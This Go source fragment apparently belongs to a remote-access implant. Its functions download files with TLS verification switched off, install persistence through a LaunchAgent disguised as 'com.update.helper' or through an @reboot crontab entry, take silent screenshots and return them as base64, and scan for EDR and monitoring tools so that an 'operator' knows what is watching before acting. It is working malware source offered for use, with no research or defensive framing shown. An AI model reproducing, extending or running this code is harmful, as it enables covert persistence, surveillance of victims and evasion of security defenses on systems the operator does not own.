func httpDownload(url, dest string) (string, error) {
	client := &http.Client{
		Timeout:   5 * time.Minute,
		Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
	}
	resp, err := client.Get(url)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("HTTP %s", resp.Status)
	}

	f, err := os.Create(dest)
	if err != nil {
		return "", err
	}
	defer f.Close()

	n, err := io.Copy(f, resp.Body)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("downloaded %d bytes -> %s", n, dest), nil
}

// persistInstall adds/removes user-level persistence: a LaunchAgent on
// macOS, an @reboot crontab entry on Linux.
func persistInstall(name string, remove bool) (string, error) {
	exe, err := os.Executable()
	if err != nil {
		return "", err
	}

	switch runtime.GOOS {
	case "darwin":
		if name == "" {
			name = "com.update.helper"
		}
		plist := filepath.Join(os.Getenv("HOME"), "Library", "LaunchAgents", name+".plist")
		if remove {
			if err := os.Remove(plist); err != nil {
				return "", err
			}
			return "removed " + plist, nil
		}
		if err := os.MkdirAll(filepath.Dir(plist), 0o755); err != nil {
			return "", err
		}
		content := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key><string>%s</string>
  <key>ProgramArguments</key>
  <array><string>%s</string></array>
  <key>RunAtLoad</key><true/>
</dict>
</plist>
`, name, exe)
		if err := os.WriteFile(plist, []byte(content), 0o644); err != nil {
			return "", err
		}
		return "installed LaunchAgent " + plist, nil

	case "linux":
		line := "@reboot " + exe
		existing := ""
		if out, err := exec.Command("crontab", "-l").Output(); err == nil {
			existing = string(out)
		}
		var lines []string
		for _, l := range strings.Split(existing, "\n") {
			trimmed := strings.TrimSpace(l)
			if trimmed == "" || trimmed == line {
				continue
			}
			lines = append(lines, l)
		}
		if !remove {
			lines = append(lines, line)
		}
		cmd := exec.Command("crontab", "-")
		cmd.Stdin = strings.NewReader(strings.Join(lines, "\n") + "\n")
		if out, err := cmd.CombinedOutput(); err != nil {
			return "", fmt.Errorf("crontab: %v: %s", err, out)
		}
		if remove {
			return "removed @reboot cron entry", nil
		}
		return "installed @reboot cron entry: " + line, nil
	}

	return "", fmt.Errorf("persist: unsupported OS %s", runtime.GOOS)
}

// takeScreenshot captures the screen (macOS only) and returns PNG base64.
func takeScreenshot() (string, error) {
	if runtime.GOOS != "darwin" {
		return "", fmt.Errorf("screenshot: darwin only")
	}
	tmp := filepath.Join(os.TempDir(), fmt.Sprintf("rg-shot-%d.png", time.Now().UnixMilli()))
	if out, err := exec.Command("screencapture", "-x", tmp).CombinedOutput(); err != nil {
		return "", fmt.Errorf("screencapture: %v: %s", err, out)
	}
	defer os.Remove(tmp)

	data, err := os.ReadFile(tmp)
	if err != nil {
		return "", err
	}
	if len(data) > maxReadBytes {
		return "", fmt.Errorf("screenshot too large (%d bytes)", len(data))
	}
	return base64.StdEncoding.EncodeToString(data), nil
}

// ------------------------------------------------------------------ */
/* defense reconnaissance                                              */
/* ------------------------------------------------------------------ */

// known security-tool process names (matched with word boundaries to
// avoid substring false positives like sysmond/sytemd)
var defenseProcNames = []string{
	"crowdstrike", "falcon", "csagent", "sentinelone", "sentinelagent",
	"carbonblack", "cbdefense", "cylancesvc", "trendmicro",
	"tmfdaemon", "defender", "mdatp", "sophos", "osqueryd", "sysmon",
	"wazuh", "elasticagent", "falco", "auditbeat", "filebeat", "splunk",
	"puppet", "sandfly", "lulu", "littlesnitch", "santad", "objective-see",
	"knockknock", "blockblock", "taskexplorer",
}

var defenseProcRegexes []*regexp.Regexp

func init() {
	for _, kw := range defenseProcNames {
		defenseProcRegexes = append(defenseProcRegexes,
			regexp.MustCompile(`\b`+regexp.QuoteMeta(kw)+`\b`))
	}
}

// checkDefenses enumerates running security tooling and known defense
// artifacts so the operator knows what is watching before acting loud.
func checkDefenses() (string, error) {
	var b strings.Builder
	found := 0

	// process scan (word-boundary matching)
	out, err := exec.Command("ps", "-axo", "pid=,comm=").CombinedOutput()
	if err == nil {
		seen := make(map[string]bool)
		for _, line := range strings.Split(string(out), "\n") {
			lower := strings.ToLower(line)
			for i, re := range defenseProcRegexes {
				if re.MatchString(lower) && !seen[defenseProcNames[i]] {
					seen[defenseProcNames[i]] = true
					found++
					fmt.Fprintf(&b, "[proc] %s\n", strings.TrimSpace(line))
					break
				}
			}
		}
	}

	// known defense artifacts
	paths := []string{
		"/Library/Little Snitch", // macOS firewall
		"/Library/Objective-See", // macOS security suite
		"/usr/local/bin/santad",  // Santa (Google)
		"/var/db/santa",          // Santa config
		"/etc/audit",             // Linux audit
		"/etc/falco",             // Falco
		"/opt/wazuh",             // Wazuh
	}
	if runtime.GOOS == "darwin" {
		paths = append(paths,
			"/Applications/Little Snitch.app",
			filepath.Join(os.Getenv("HOME"), "Library", "Application Support", "Objective-See"),
		)
	}
	for _, p := range paths {
		if _, err := os.Stat(p); err == nil {
			found++
			fmt.Fprintf(&b, "[file] %s\n", p)
		}
	}

	// macOS: Endpoint Security framework clients (system extensions)
	if runtime.GOOS == "darwin" {
		if out, err := exec.Command("systemextensionsctl", "list").CombinedOutput(); err == nil {
			text := string(out)
			if strings.Contains(text, "endpoint-security") || strings.Contains(text, "com.apple.endpoint") {
				found++
				fmt.Fprintln(&b, "[esf]  Endpoint Security system extensions present:")
				for _, line := range strings.Split(text, "\n") {
					if strings.Contains(line, "endpoint") {
						fmt.Fprintf(&b, "       %s\n", strings.TrimSpace(line))
					}
				}
			}
		}
	}

	// Linux: active monitoring services
	if runtime.GOOS == "linux" {
		for _, svc := range []string{"auditd", "falco", "wazuh-manager", "sysmon", "osqueryd"} {
			if out, err := exec.Command("systemctl", "is-active", svc).CombinedOutput(); err == nil &&
				strings.TrimSpace(string(out)) == "active" {
				found++
				fmt.Fprintf(&b, "[svc]  %s is active\n", svc)
			}
		}
	}

	if found == 0 {
		return "no obvious security tooling detected (process scan + known paths)", nil
	}
	return fmt.Sprintf("%d defense indicator(s):\n%s", found, b.String()), nil
}
